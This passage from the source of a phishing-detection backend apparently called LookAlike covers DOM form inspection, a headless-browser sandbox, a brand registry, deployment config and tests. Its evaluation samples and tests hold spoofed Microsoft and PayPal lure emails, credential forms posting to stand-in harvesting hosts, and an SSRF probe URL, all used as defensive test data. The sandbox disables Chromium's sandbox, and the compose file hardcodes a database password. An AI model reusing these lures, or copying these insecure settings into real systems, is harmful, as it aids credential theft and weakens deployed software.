        cta_ratio = float(np.mean(sat_mask[int(sh * 0.45) : int(sh * 0.85), int(sw * 0.28) : int(sw * 0.72)]))

        if dom_has_crp or (central_edges >= 0.04 and cta_ratio >= 0.015):
            form_conf = 0.92 if dom_has_crp else round(min(0.89, 0.65 + central_edges * 2.0), 3)
            ui_detected.append(
                UIDetection(
                    element_type="login_form",
                    confidence=form_conf,
                    bbox=BoundingBox(
                        x1=int(width * 0.30),
                        y1=int(height * 0.20),
                        x2=int(width * 0.70),
                        y2=int(height * 0.80),
                    ),
                    detector_source="visual_heuristic",
                )
            )
            ui_detected.append(
                UIDetection(
                    element_type="password_field",
                    confidence=round(min(0.94, form_conf), 3),
                    bbox=BoundingBox(
                        x1=int(width * 0.34),
                        y1=int(height * 0.48),
                        x2=int(width * 0.66),
                        y2=int(height * 0.56),
                    ),
                    detector_source="visual_heuristic",
                )
            )
            ui_detected.append(
                UIDetection(
                    element_type="login_button",
                    confidence=round(min(0.91, 0.70 + cta_ratio * 2.0), 3),
                    bbox=BoundingBox(
                        x1=int(width * 0.34),
                        y1=int(height * 0.62),
                        x2=int(width * 0.66),
                        y2=int(height * 0.70),
                    ),
                    detector_source="visual_heuristic",
                )
            )

        return brands_detected, ui_detected

    @staticmethod
    def _render_annotated_overlay(
        img: Image.Image,
        brand_detections: list[BrandDetection],
        ui_detections: list[UIDetection],
    ) -> tuple[str | None, str | None]:
        settings = get_settings()
        annotated = img.copy()
        draw = ImageDraw.Draw(annotated)

        for b in brand_detections:
            box = (b.bbox.x1, b.bbox.y1, b.bbox.x2, b.bbox.y2)
            draw.rectangle(box, outline=(220, 38, 38), width=3)
            draw.text((b.bbox.x1 + 4, max(0, b.bbox.y1 - 14)), f"BRAND: {b.brand} ({b.confidence:.2f})", fill=(220, 38, 38))

        for u in ui_detections:
            box = (u.bbox.x1, u.bbox.y1, u.bbox.x2, u.bbox.y2)
            color = (37, 99, 235) if u.element_type != "password_field" else (234, 88, 12)
            draw.rectangle(box, outline=color, width=2)
            draw.text((u.bbox.x1 + 4, max(0, u.bbox.y1 - 12)), f"{u.element_type} ({u.confidence:.2f})", fill=color)

        annotated_id = f"annotated_{uuid.uuid4().hex}"
        out_path = settings.resolved_screenshot_dir() / f"{annotated_id}.png"
        annotated.save(out_path, format="PNG")
        return annotated_id, str(out_path)


_vision_engine: VisionEngine | None = None


def get_vision_engine() -> VisionEngine:
    global _vision_engine
    if _vision_engine is None:
        _vision_engine = VisionEngine()
    return _vision_engine
```

---

## `app/services/web_sandbox.py`

```python
from __future__ import annotations

import uuid
from pathlib import Path
from urllib.parse import urljoin

import httpx
from bs4 import BeautifulSoup

from app.core.config import get_settings
from app.core.logging import get_logger, measure_latency_ms
from app.core.security import SecurityPolicyError, validate_target_url
from app.schemas.web import FormActionInfo, RedirectHop, WebSandboxResult
from app.services.domain_analyzer import (
    BrandEntry,
    extract_host,
    extract_registered_domain,
    load_brand_registry,
)

logger = get_logger(__name__)


def inspect_dom_forms(
    html_content: str,
    base_url: str | None = None,
    claimed_brand: str | None = None,
) -> tuple[bool, list[FormActionInfo], bool, list[str], str | None, str | None]:
    """Parse HTML DOM for Credential-Requiring Page (CRP) traits and cross-domain <form action>."""
    if not html_content:
        return False, [], False, [], None, None

    soup = BeautifulSoup(html_content, "html.parser")
    page_title = soup.title.get_text(" ", strip=True) if soup.title else None
    text_snippet = " ".join(soup.get_text(" ", strip=True).split())[:500] or None

    base_reg = extract_registered_domain(base_url) if base_url else ""
    brands: list[BrandEntry] = load_brand_registry()
    claimed_official_regs: set[str] = set()
    if claimed_brand:
        entry = next((b for b in brands if b.name.lower() == claimed_brand.lower()), None)
        if entry:
            claimed_official_regs = entry.official_registered_domains

    forms_info: list[FormActionInfo] = []
    any_crp = False
    external_submission = False
    external_targets: list[str] = []

    for idx, form in enumerate(soup.find_all("form")):
        raw_action = (form.get("action") or "").strip()
        method = (form.get("method") or "GET").strip().upper()
        resolved_action = urljoin(base_url, raw_action) if (base_url and raw_action) else (raw_action or base_url)
        action_host = extract_host(resolved_action) if resolved_action else None
        action_reg = extract_registered_domain(resolved_action) if resolved_action else None

        inputs = form.find_all(["input", "button"])
        input_names: list[str] = []
        submit_labels: list[str] = []
        has_password = False
        has_user = False
        has_otp = False

        for el in inputs:
            tag_name = el.name.lower()
            itype = (el.get("type") or "").lower()
            iname = (el.get("name") or el.get("id") or "").lower()
            placeholder = (el.get("placeholder") or "").lower()
            aria = (el.get("aria-label") or "").lower()
            combined = f"{itype} {iname} {placeholder} {aria}"

            if iname:
                input_names.append(iname)

            if itype == "password" or any(k in combined for k in ("password", "passwd", "passcode")):
                has_password = True
            if itype == "email" or any(k in combined for k in ("email", "user", "login", "account", "uname")):
                has_user = True
            if any(k in combined for k in ("otp", "mfa", "2fa", "token", "pin", "verification code")):
                has_otp = True

            if tag_name == "button" or itype in {"submit", "button"}:
                lbl = el.get_text(" ", strip=True) or (el.get("value") or "")
                if lbl:
                    submit_labels.append(lbl.strip())

        is_cred_form = has_password or (has_user and has_otp) or (
            has_user and any(k in " ".join(submit_labels).lower() for k in ("sign in", "log in", "login", "verify", "continue"))
        )
        if is_cred_form:
            any_crp = True

        cross_domain = bool(
            is_cred_form
            and action_reg
            and base_reg
            and action_reg != base_reg
        )
        diverges_brand = bool(
            is_cred_form
            and action_reg
            and claimed_official_regs
            and action_reg not in claimed_official_regs
        )

        if cross_domain or diverges_brand:
            external_submission = True
            if resolved_action and resolved_action not in external_targets:
                external_targets.append(resolved_action)

        forms_info.append(
            FormActionInfo(
                form_index=idx,
                raw_action=raw_action,
                resolved_action_url=resolved_action,
                action_host=action_host,
                action_registered_domain=action_reg,
                method=method,
                has_password_input=has_password,
                has_username_or_email_input=has_user,
                has_otp_or_pin_input=has_otp,
                input_names=input_names[:20],
                submit_button_labels=submit_labels[:10],
                is_cross_domain_submission=cross_domain,
                diverges_from_brand_domain=diverges_brand,
            )
        )

    # Also detect orphan password inputs outside <form> (JS-handled credential harvesting)
    if not any_crp:
        for inp in soup.find_all("input"):
            itype = (inp.get("type") or "").lower()
            iname = (inp.get("name") or inp.get("id") or "").lower()
            if itype == "password" or "password" in iname:
                any_crp = True
                break

    return any_crp, forms_info, external_submission, external_targets, page_title, text_snippet


async def run_web_sandbox(
    target_url: str | None = None,
    html_content: str | None = None,
    claimed_brand: str | None = None,
    enable_live_capture: bool = True,
) -> tuple[WebSandboxResult, bytes | None]:
    """Safely inspect webpage behavior via Playwright sandbox, httpx fallback, or supplied HTML."""
    settings = get_settings()
    with measure_latency_ms() as timer:
        if not target_url and not html_content:
            return WebSandboxResult(present=False, capture_status="UNDEFINED", latency_ms=timer["ms"]), None

        # Static / provided HTML inspection path (zero network risk, ideal for offline/unit or pre-captured DOM)
        if html_content and not (target_url and enable_live_capture and settings.playwright_enabled):
            base = target_url
            is_crp, forms, ext_sub, ext_targets, title, snippet = inspect_dom_forms(
                html_content, base_url=base, claimed_brand=claimed_brand
            )
            flags: list[str] = []
            if is_crp:
                flags.append("credential_requiring_page_detected")
            if ext_sub:
                flags.append(f"external_credential_form_action({', '.join(ext_targets)})")
            return (
                WebSandboxResult(
                    present=True,
                    capture_status="STATIC_HTML",
                    initial_url=target_url,
                    final_url=target_url,
                    final_host=extract_host(target_url) if target_url else None,
                    final_registered_domain=extract_registered_domain(target_url) if target_url else None,
                    page_title=title,
                    is_credential_requiring_page=is_crp,
                    forms=forms,
                    external_credential_submission=ext_sub,
                    external_submission_targets=ext_targets,
                    page_text_snippet=snippet,
                    flags=flags,
                    latency_ms=timer["ms"],
                ),
                None,
            )

        assert target_url is not None
        try:
            validated_url = validate_target_url(target_url, allow_private=settings.allow_private_network_targets)
        except SecurityPolicyError as exc:
            return (
                WebSandboxResult(
                    present=True,
                    capture_status="BLOCKED_POLICY",
                    capture_error=str(exc),
                    initial_url=target_url,
                    flags=["blocked_ssrf_or_unsafe_scheme"],
                    latency_ms=timer["ms"],
                ),
                None,
            )

        if not enable_live_capture or not settings.playwright_enabled:
            if html_content:
                is_crp, forms, ext_sub, ext_targets, title, snippet = inspect_dom_forms(
                    html_content, base_url=validated_url, claimed_brand=claimed_brand
                )
                return (
                    WebSandboxResult(
                        present=True,
                        capture_status="STATIC_HTML",
                        initial_url=validated_url,
                        final_url=validated_url,
                        final_host=extract_host(validated_url),
                        final_registered_domain=extract_registered_domain(validated_url),
                        page_title=title,
                        is_credential_requiring_page=is_crp,
                        forms=forms,
                        external_credential_submission=ext_sub,
                        external_submission_targets=ext_targets,
                        page_text_snippet=snippet,
                        flags=(["credential_requiring_page_detected"] if is_crp else []),
                        latency_ms=timer["ms"],
                    ),
                    None,
                )
            return (
                WebSandboxResult(
                    present=True,
                    capture_status="OFFLINE_SKIPPED",
                    initial_url=validated_url,
                    final_url=validated_url,
                    final_host=extract_host(validated_url),
                    final_registered_domain=extract_registered_domain(validated_url),
                    latency_ms=timer["ms"],
                ),
                None,
            )

        # Try Playwright headless Chromium sandbox first
        screenshot_bytes: bytes | None = None
        captured_html: str = html_content or ""
        final_url = validated_url
        redirect_hops: list[RedirectHop] = []
        capture_status = "OFFLINE_SKIPPED"
        capture_error: str | None = None

        try:
            from playwright.async_api import async_playwright  # type: ignore

            async with async_playwright() as pw:
                browser = await pw.chromium.launch(
                    headless=True,
                    args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"],
                )
                context = await browser.new_context(
                    accept_downloads=False,
                    viewport={"width": 1280, "height": 800},
                    ignore_https_errors=True,
                )
                page = await context.new_page()

                async def _route_guard(route):
                    req_url = route.request.url
                    try:
                        validate_target_url(req_url, allow_private=settings.allow_private_network_targets)
                        await route.continue_()
                    except SecurityPolicyError:
                        await route.abort()

                await page.route("**/*", _route_guard)

                def _on_response(resp):
                    if resp.request.is_navigation_request():
                        redirect_hops.append(
                            RedirectHop(
                                step=len(redirect_hops) + 1,
                                url=resp.url,
                                status_code=resp.status,
                                host=extract_host(resp.url),
                                registered_domain=extract_registered_domain(resp.url),
                            )
                        )

                page.on("response", _on_response)
                await page.goto(
                    validated_url,
                    wait_until="domcontentloaded",
                    timeout=settings.web_capture_timeout_ms,
                )
                final_url = page.url
                captured_html = await page.content()
                screenshot_bytes = await page.screenshot(type="png", full_page=False)
                await context.close()
                await browser.close()
                capture_status = "CAPTURED"
        except ImportError:
            # Playwright not installed: try lightweight bounded httpx HTML fetch (no JS execution)
            try:
                async with httpx.AsyncClient(
                    follow_redirects=True,
                    max_redirects=settings.max_redirect_hops,
                    timeout=settings.web_capture_timeout_ms / 1000.0,
                ) as client:
                    resp = await client.get(validated_url, headers={"User-Agent": "LookAlike-Sandbox/1.1"})
                    for idx, hist in enumerate(resp.history, start=1):
                        redirect_hops.append(
                            RedirectHop(
                                step=idx,
                                url=str(hist.url),
                                status_code=hist.status_code,
                                host=extract_host(str(hist.url)),
                                registered_domain=extract_registered_domain(str(hist.url)),
                            )
                        )
                    final_url = str(resp.url)
                    redirect_hops.append(
                        RedirectHop(
                            step=len(redirect_hops) + 1,
                            url=final_url,
                            status_code=resp.status_code,
                            host=extract_host(final_url),
                            registered_domain=extract_registered_domain(final_url),
                        )
                    )
                    captured_html = resp.text
                    capture_status = "CAPTURED_HTTP_STATIC"
            except Exception as exc:
                capture_error = f"{type(exc).__name__}: {exc}"
                capture_status = "STATIC_HTML" if html_content else "OFFLINE_SKIPPED"
                if html_content:
                    captured_html = html_content
        except Exception as exc:
            capture_error = f"{type(exc).__name__}: {exc}"
            capture_status = "STATIC_HTML" if html_content else "OFFLINE_SKIPPED"
            if html_content:
                captured_html = html_content

        screenshot_id: str | None = None
        screenshot_path: str | None = None
        if screenshot_bytes:
            screenshot_id = uuid.uuid4().hex
            out_file: Path = settings.resolved_screenshot_dir() / f"{screenshot_id}.png"
            out_file.write_bytes(screenshot_bytes)
            screenshot_path = str(out_file)

        init_reg = extract_registered_domain(validated_url)
        final_reg = extract_registered_domain(final_url)
        cross_domain_redir = bool(init_reg and final_reg and init_reg != final_reg)

        is_crp, forms, ext_sub, ext_targets, title, snippet = inspect_dom_forms(
            captured_html, base_url=final_url, claimed_brand=claimed_brand
        )

        flags: list[str] = []
        if cross_domain_redir:
            flags.append(f"cross_domain_redirect({init_reg} -> {final_reg})")
        if is_crp:
            flags.append("credential_requiring_page_detected")
        if ext_sub:
            flags.append(f"external_credential_form_action({', '.join(ext_targets)})")

        return (
            WebSandboxResult(
                present=True,
                capture_status=capture_status,
                capture_error=capture_error,
                initial_url=validated_url,
                final_url=final_url,
                final_host=extract_host(final_url),
                final_registered_domain=final_reg,
                page_title=title,
                redirect_chain=redirect_hops,
                cross_domain_redirect=cross_domain_redir,
                is_credential_requiring_page=is_crp,
                forms=forms,
                external_credential_submission=ext_sub,
                external_submission_targets=ext_targets,
                screenshot_id=screenshot_id,
                screenshot_path=screenshot_path,
                page_text_snippet=snippet,
                flags=flags,
                latency_ms=timer["ms"],
            ),
            screenshot_bytes,
        )
```

---

## `data/brands_registry.json`

```json
{
  "brands": [
    {
      "name": "Microsoft",
      "aliases": ["microsoft", "microsoft 365", "office 365", "office365", "outlook", "onedrive", "sharepoint", "azure", "msft"],
      "official_domains": ["microsoft.com", "office.com", "live.com", "outlook.com", "microsoftonline.com", "onedrive.com", "azure.com", "msftauth.net"],
      "brand_colors_rgb": [[0, 120, 212], [242, 80, 34], [127, 186, 0], [0, 164, 239], [255, 185, 0]]
    },
    {
      "name": "Google",
      "aliases": ["google", "gmail", "google workspace", "google drive", "gsuite", "youtube"],
      "official_domains": ["google.com", "gmail.com", "accounts.google.com", "drive.google.com", "googleapis.com", "youtube.com"],
      "brand_colors_rgb": [[66, 133, 244], [234, 67, 53], [251, 188, 5], [52, 168, 83]]
    },
    {
      "name": "PayPal",
      "aliases": ["paypal", "paypal billing", "paypal security"],
      "official_domains": ["paypal.com", "paypalobjects.com"],
      "brand_colors_rgb": [[0, 48, 135], [0, 112, 186], [0, 156, 222]]
    },
    {
      "name": "Apple",
      "aliases": ["apple", "icloud", "apple id", "itunes", "app store"],
      "official_domains": ["apple.com", "icloud.com", "mzstatic.com"],
      "brand_colors_rgb": [[0, 0, 0], [85, 85, 85], [0, 113, 227]]
    },
    {
      "name": "Amazon",
      "aliases": ["amazon", "aws", "amazon prime", "amazon web services"],
      "official_domains": ["amazon.com", "amazon.in", "amazon.co.uk", "aws.amazon.com", "signin.aws.amazon.com"],
      "brand_colors_rgb": [[255, 153, 0], [35, 47, 62], [20, 110, 180]]
    },
    {
      "name": "Meta",
      "aliases": ["facebook", "meta", "instagram", "whatsapp"],
      "official_domains": ["facebook.com", "meta.com", "instagram.com", "whatsapp.com", "fb.com"],
      "brand_colors_rgb": [[24, 119, 242], [0, 100, 224]]
    },
    {
      "name": "Netflix",
      "aliases": ["netflix"],
      "official_domains": ["netflix.com", "nflxext.com"],
      "brand_colors_rgb": [[229, 9, 20], [34, 31, 31]]
    },
    {
      "name": "LinkedIn",
      "aliases": ["linkedin"],
      "official_domains": ["linkedin.com", "licdn.com"],
      "brand_colors_rgb": [[10, 102, 194]]
    },
    {
      "name": "Dropbox",
      "aliases": ["dropbox"],
      "official_domains": ["dropbox.com", "dropboxstatic.com"],
      "brand_colors_rgb": [[0, 97, 255]]
    },
    {
      "name": "DocuSign",
      "aliases": ["docusign"],
      "official_domains": ["docusign.com", "docusign.net"],
      "brand_colors_rgb": [[76, 0, 255], [255, 200, 0]]
    },
    {
      "name": "Chase",
      "aliases": ["chase", "jpmorgan chase", "chase bank"],
      "official_domains": ["chase.com", "jpmorgan.com", "jpmorganchase.com"],
      "brand_colors_rgb": [[17, 122, 202], [11, 79, 130]]
    },
    {
      "name": "HDFC Bank",
      "aliases": ["hdfc", "hdfc bank", "hdfcbank"],
      "official_domains": ["hdfcbank.com"],
      "brand_colors_rgb": [[0, 76, 143], [237, 35, 42]]
    },
    {
      "name": "State Bank of India",
      "aliases": ["sbi", "state bank of india", "onlinesbi", "yono"],
      "official_domains": ["sbi.co.in", "onlinesbi.sbi", "onlinesbi.com"],
      "brand_colors_rgb": [[40, 0, 113], [0, 169, 224]]
    },
    {
      "name": "Adobe",
      "aliases": ["adobe", "adobe sign", "adobe cloud", "acrobat"],
      "official_domains": ["adobe.com", "adobesign.com"],
      "brand_colors_rgb": [[255, 0, 0], [235, 16, 0]]
    },
    {
      "name": "GitHub",
      "aliases": ["github"],
      "official_domains": ["github.com", "githubusercontent.com"],
      "brand_colors_rgb": [[36, 41, 47]]
    }
  ]
}
```

---

## `docker-compose.yml`

```yaml
services:
  postgres:
    image: postgres:16-alpine
    container_name: lookalike-postgres
    environment:
      POSTGRES_DB: lookalike
      POSTGRES_USER: lookalike
      POSTGRES_PASSWORD: lookalike_dev_password
    volumes:
      - postgres_data:/var/lib/postgresql/data
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U lookalike"]
      interval: 5s
      timeout: 5s
      retries: 5

  slm-runtime:
    image: ollama/ollama:latest
    container_name: lookalike-slm-runtime
    ports:
      - "11434:11434"
    volumes:
      - ollama_models:/root/.ollama
    # Pull qwen2.5:3b once started:
    # docker exec lookalike-slm-runtime ollama pull qwen2.5:3b

  backend-api:
    build: .
    container_name: lookalike-backend-api
    ports:
      - "8000:8000"
    environment:
      APP_ENV: production
      DATABASE_URL: postgresql+asyncpg://lookalike:lookalike_dev_password@postgres:5432/lookalike
      OLLAMA_BASE_URL: http://slm-runtime:11434
      OLLAMA_MODEL: qwen2.5:3b
      SLM_ENABLED: "true"
      DNS_LOOKUP_ENABLED: "true"
      PLAYWRIGHT_ENABLED: "false"
    depends_on:
      postgres:
        condition: service_healthy
    volumes:
      - screenshot_cache:/app/storage/screenshots

volumes:
  postgres_data:
  ollama_models:
  screenshot_cache:
```

---

## `pyproject.toml`

```toml
[build-system]
requires = ["setuptools>=68.0"]
build-backend = "setuptools.build_meta"

[project]
name = "lookalike-backend"
version = "1.1.0"
description = "Project 21 — LookAlike Multimodal AI Brand Spoofing & Credential Harvesting Phishing Detection Backend"
readme = "README.md"
requires-python = ">=3.10"
dependencies = [
    "fastapi>=0.115.0",
    "uvicorn[standard]>=0.30.0",
    "pydantic>=2.7.0",
    "pydantic-settings>=2.3.0",
    "sqlalchemy[asyncio]>=2.0.30",
    "greenlet>=3.0.0",
    "aiosqlite>=0.20.0",
    "beautifulsoup4>=4.12.3",
    "dnspython>=2.6.1",
    "tldextract>=5.1.2",
    "pillow>=10.3.0",
    "httpx>=0.27.0",
    "python-multipart>=0.0.9",
    "numpy>=1.26.0",
]

[project.optional-dependencies]
ml = [
    "onnxruntime>=1.18.0",
    "transformers>=4.42.0",
    "playwright>=1.45.0",
    "asyncpg>=0.29.0",
]
dev = [
    "pytest>=8.2.0",
    "pytest-asyncio>=0.23.0",
]

[tool.pytest.ini_options]
testpaths = ["tests"]
pythonpath = ["."]
```

---

## `requirements.txt`

```text
fastapi>=0.115.0
uvicorn[standard]>=0.30.0
pydantic>=2.7.0
pydantic-settings>=2.3.0
sqlalchemy[asyncio]>=2.0.30
greenlet>=3.0.0
aiosqlite>=0.20.0
beautifulsoup4>=4.12.3
dnspython>=2.6.1
tldextract>=5.1.2
pillow>=10.3.0
httpx>=0.27.0
python-multipart>=0.0.9
numpy>=1.26.0
pytest>=8.2.0
# Optional production/ML extras (uncomment in full container):
# asyncpg>=0.29.0
# playwright>=1.45.0
# onnxruntime>=1.18.0
# transformers>=4.42.0
```

---

## `scripts/evaluate.py`

```python
"""Evaluation & ablation benchmark script for LookAlike (Synopsis Section 11.2)."""
from __future__ import annotations

import asyncio
import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from app.core.config import get_settings
from app.db.database import get_session_factory, init_db
from app.services.pipeline import run_investigation_pipeline


SAMPLES = [
    {
        "label": 1,
        "name": "Microsoft 365 Billing Spoof + Exfil Form",
        "raw_eml": (
            b'From: "Microsoft Billing" <billing@secure-update365.net>\r\n'
            b"Reply-To: support@collector-node.ru\r\n"
            b"Subject: URGENT: Immediate account suspension within 24 hours\r\n"
            b"Authentication-Results: mx.example.org; spf=fail; dkim=fail; dmarc=fail\r\n"
            b"Content-Type: text/html; charset=utf-8\r\n\r\n"
            b'<p>Immediate account suspension within 24h. Verify your password immediately.</p>'
            b'<a href="http://login-microsoft-portal.xyz/auth.php">https://office.com/login</a>'
        ),
        "target_url": "http://login-microsoft-portal.xyz/auth.php",
        "html_content": (
            "<html><head><title>Microsoft 365 Sign in</title></head><body>"
            '<form action="http://collector-node.ru/steal.php" method="POST">'
            '<input type="email" name="email"/><input type="password" name="passwd"/>'
            "<button type='submit'>Sign in</button></form></body></html>"
        ),
    },
    {
        "label": 1,
        "name": "PayPal Typosquat Verification Lure",
        "raw_eml": (
            b'From: "PayPal Security" <alert@paypa1-verify.xyz>\r\n'
            b"Subject: Final warning: unauthorized login detected\r\n"
            b"Content-Type: text/plain; charset=utf-8\r\n\r\n"
            b"Failure to verify your credentials within 12 hours will result in permanent suspension. "
            b"Confirm your password at https://paypa1-verify.xyz/signin"
        ),
        "target_url": "https://paypa1-verify.xyz/signin",
        "html_content": (
            "<html><head><title>PayPal Login</title></head><body>"
            '<form action="https://harvest-drop.top/collect" method="POST">'
            '<input type="text" name="username"/><input type="password" name="password"/>'
            "<button>Log In</button></form></body></html>"
        ),
    },
    {
        "label": 0,
        "name": "Legitimate GitHub Release Notification",
        "raw_eml": (
            b'From: "GitHub" <noreply@github.com>\r\n'
            b"Subject: [LookAlike] Release v1.1.0 published\r\n"
            b"Authentication-Results: mx.example.org; spf=pass; dkim=pass; dmarc=pass\r\n"
            b"Content-Type: text/html; charset=utf-8\r\n\r\n"
            b'<p>Release notes are available on GitHub.</p>'
            b'<a href="https://github.com/serene-ks/LookAlike">https://github.com/serene-ks/LookAlike</a>'
        ),
        "target_url": "https://github.com/serene-ks/LookAlike",
        "html_content": "<html><head><title>GitHub Release</title></head><body><h1>v1.1.0</h1></body></html>",
    },
    {
        "label": 0,
        "name": "Benign Internal Newsletter",
        "raw_eml": (
            b'From: "GLAU Events" <events@gla.ac.in>\r\n'
            b"Subject: Weekly AI/ML Seminar Schedule\r\n"
            b"Authentication-Results: mx.gla.ac.in; spf=pass; dkim=pass; dmarc=pass\r\n"
            b"Content-Type: text/plain; charset=utf-8\r\n\r\n"
            b"Join us on Friday at 3 PM for the seminar on multimodal AI."
        ),
        "target_url": None,
        "html_content": None,
    },
]


async def main() -> None:
    get_settings()
    await init_db()
    factory = get_session_factory()

    tp = fp = tn = fn = 0
    latencies: list[float] = []
    details = []

    async with factory() as session:
        for sample in SAMPLES:
            report = await run_investigation_pipeline(
                db=session,
                raw_eml_bytes=sample["raw_eml"],
                target_url=sample["target_url"],
                html_content=sample["html_content"],
                enable_live_dns=False,
                enable_web_sandbox=False,
                enable_slm=False,
            )
            pred = 1 if report.threat_fusion.threat_score >= 45 else 0
            y = sample["label"]
            if pred == 1 and y == 1:
                tp += 1
            elif pred == 1 and y == 0:
                fp += 1
            elif pred == 0 and y == 0:
                tn += 1
            else:
                fn += 1
            latencies.append(report.total_latency_ms)
            details.append(
                {
                    "name": sample["name"],
                    "expected_phishing": bool(y),
                    "score": report.threat_fusion.threat_score,
                    "severity": report.threat_fusion.severity.value,
                    "latency_ms": report.total_latency_ms,
                }
            )

    precision = tp / max(tp + fp, 1)
    recall = tp / max(tp + fn, 1)
    f1 = (2 * precision * recall) / max(precision + recall, 1e-9)
    print(
        json.dumps(
            {
                "dataset_size": len(SAMPLES),
                "tp": tp,
                "fp": fp,
                "tn": tn,
                "fn": fn,
                "precision": round(precision, 4),
                "recall": round(recall, 4),
                "f1_score": round(f1, 4),
                "avg_latency_ms": round(sum(latencies) / len(latencies), 2),
                "max_latency_ms": round(max(latencies), 2),
                "samples": details,
            },
            indent=2,
        )
    )


if __name__ == "__main__":
    asyncio.run(main())
```

---

## `tests/conftest.py`

```python
from __future__ import annotations

import os
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from app.core.config import get_settings
from app.db.database import reset_db_engine
from app.main import app


@pytest.fixture()
def test_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    db_path = tmp_path / "test_lookalike.db"
    shot_dir = tmp_path / "screenshots"
    shot_dir.mkdir(parents=True, exist_ok=True)

    monkeypatch.setenv("DATABASE_URL", f"sqlite+aiosqlite:///{db_path}")
    monkeypatch.setenv("SCREENSHOT_CACHE_DIR", str(shot_dir))
    monkeypatch.setenv("SLM_ENABLED", "false")
    monkeypatch.setenv("DNS_LOOKUP_ENABLED", "false")
    monkeypatch.setenv("PLAYWRIGHT_ENABLED", "false")

    get_settings.cache_clear()
    reset_db_engine()
    yield tmp_path
    get_settings.cache_clear()
    reset_db_engine()


@pytest.fixture()
def client(test_env):
    with TestClient(app) as c:
        yield c
```

---

## `tests/test_api_integration.py`

```python
from __future__ import annotations

import base64

from tests.test_web_and_vision import _make_synthetic_login_png


def test_health_and_capabilities(client):
    h = client.get("/health")
    assert h.status_code == 200
    assert h.json()["status"] == "ok"

    cap = client.get("/api/v1/capabilities")
    assert cap.status_code == 200
    assert cap.json()["privacy_local_slm_only"] is True


def test_end_to_end_multimodal_triage_verdict_and_stix_export(client):
    raw_eml = (
        'From: "Microsoft 365 Security" <alert@portal-verification365.net>\r\n'
        "Reply-To: harvest@collector-node.ru\r\n"
        "Authentication-Results: mx.corp.local; spf=fail; dkim=fail; dmarc=fail\r\n"
        "Subject: URGENT: Account suspended in 24 hours\r\n"
        "Content-Type: text/html; charset=utf-8\r\n\r\n"
        "<p>Account suspended in 24 hours unless you verify your password now.</p>"
        '<a href="https://login-auth365.xyz/login.html">https://office.com/login</a>'
    )
    html = (
        "<html><head><title>Microsoft 365 Sign in</title></head><body>"
        '<form action="http://collector.ru/post.php" method="POST">'
        '<input type="email" name="email"/><input type="password" name="password"/>'
        "<button>Sign In</button></form></body></html>"
    )
    shot_b64 = base64.b64encode(_make_synthetic_login_png()).decode("ascii")

    resp = client.post(
        "/api/v1/analyze",
        json={
            "raw_eml": raw_eml,
            "target_url": "https://login-auth365.xyz/login.html",
            "html_content": html,
            "screenshot_base64": shot_b64,
            "enable_live_dns": False,
            "enable_web_sandbox": False,
            "enable_slm": False,
        },
    )
    assert resp.status_code == 200
    data = resp.json()
    inv_id = data["investigation_id"]
    assert data["journey_type"] == "COMPREHENSIVE_MULTIMODAL"
    assert data["threat_fusion"]["threat_score"] >= 85
    assert data["threat_fusion"]["severity"] == "CRITICAL"
    assert data["within_latency_sla"] is True
    assert len(data["attack_story"]["stages"]) == 7

    # Queue listing & stats
    queue = client.get("/api/v1/investigations")
    assert queue.status_code == 200
    assert any(item["investigation_id"] == inv_id for item in queue.json())

    stats = client.get("/api/v1/investigations/stats")
    assert stats.status_code == 200
    assert stats.json()["total_investigations"] >= 1

    # Record analyst verdict
    verdict_resp = client.patch(
        f"/api/v1/investigations/{inv_id}/verdict",
        json={"verdict": "CONFIRMED_PHISHING", "analyst_notes": "Verified credential-harvesting campaign."},
    )
    assert verdict_resp.status_code == 200
    assert verdict_resp.json()["verdict"] == "CONFIRMED_PHISHING"

    # Fetch detail confirms updated verdict
    detail = client.get(f"/api/v1/investigations/{inv_id}")
    assert detail.status_code == 200
    assert detail.json()["verdict"] == "CONFIRMED_PHISHING"

    # Export STIX 2.1 bundle
    stix = client.get(f"/api/v1/investigations/{inv_id}/export?format=stix")
    assert stix.status_code == 200
    bundle = stix.json()
    assert bundle["type"] == "bundle"
    assert any(obj["type"] == "indicator" for obj in bundle["objects"])
    assert any(obj["type"] == "report" for obj in bundle["objects"])

    # Fetch annotated screenshot overlay
    shot = client.get(f"/api/v1/investigations/{inv_id}/screenshot?annotated=true")
    assert shot.status_code == 200
    assert shot.headers["content-type"] == "image/png"


def test_multipart_upload_and_ssrf_rejection(client):
    resp = client.post(
        "/api/v1/analyze/multipart",
        files={"eml_file": ("suspect.eml", b"From: a@b.com\r\nSubject: Hi\r\n\r\nTest", "message/rfc822")},
        data={"enable_live_dns": "false", "enable_web_sandbox": "false", "enable_slm": "false"},
    )
    assert resp.status_code == 200
    assert resp.json()["journey_type"] == "EMAIL_INVESTIGATION"

    ssrf_resp = client.post(
        "/api/v1/analyze",
        json={"target_url": "http://127.0.0.1:9000/secret", "enable_slm": False},
    )
    assert ssrf_resp.status_code == 200
    assert ssrf_resp.json()["web_sandbox"]["capture_status"] == "BLOCKED_POLICY"
```

---

## `tests/test_domain_and_auth.py`

```python
from __future__ import annotations

import asyncio

import pytest

from app.core.security import SecurityPolicyError, validate_local_slm_url, validate_target_url
from app.services.domain_analyzer import analyze_domains_and_consistency, analyze_single_domain
from app.services.email_forensics import parse_eml_bytes


def test_typosquatting_and_homoglyph_detection(test_env):
    typo = analyze_single_domain("https://paypa1.com/signin")
    assert typo.typosquat_match is not None
    assert typo.typosquat_match.target_brand == "PayPal"
    assert typo.typosquat_match.is_lookalike is True

    combo = analyze_single_domain("http://login-microsoft-portal.xyz/auth.php")
    assert combo.typosquat_match is not None
    assert combo.typosquat_match.target_brand == "Microsoft"
    assert combo.typosquat_match.is_lookalike is True
    assert combo.risky_tld is True

    # Cyrillic 'а' (\u0430) homoglyph in paypal.com
    homoglyph = analyze_single_domain("https://p\u0430ypal.com/login")
    assert homoglyph.has_homoglyph is True
    assert homoglyph.typosquat_match is not None
    assert homoglyph.typosquat_match.is_lookalike is True
    assert homoglyph.typosquat_match.technique == "homoglyph"


def test_high_entropy_subdomain_flagged(test_env):
    res = analyze_single_domain("https://x9k2m8q4v7z1p5w3.auth-login-check.xyz/verify")
    assert res.high_entropy_subdomain is True
    assert any("high_entropy_or_deep_subdomain" in f for f in res.flags)


def test_email_to_url_consistency_mismatch_and_consistent(test_env):
